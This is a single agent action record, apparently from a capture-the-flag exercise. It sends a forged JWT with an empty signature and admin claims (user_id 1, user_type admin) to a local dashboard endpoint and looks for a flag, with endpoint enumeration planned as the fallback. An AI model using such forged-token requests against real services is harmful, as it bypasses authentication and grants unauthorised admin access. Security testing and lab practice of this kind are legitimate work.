# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 构造user_id=1+user_type=admin的JWT空签名请求访问dashboard

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 若返回200且含flag则成功，否则记录负向证据并转向端点枚举","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6ImFkbWluIiwidXNlcl9pZCI6MSwidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs","https":"auto","keyword":"flag","method":"GET","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32791/dashboard"},"human_readable_thought":"构造user_id=1+user_type=admin的JWT空签名请求访问dashboard","identifier":"jwt_user_id_1_admin_tamper","next_movements":[{"id":"jwt_user_id_admin_tamper","op":"doing"}]}
```

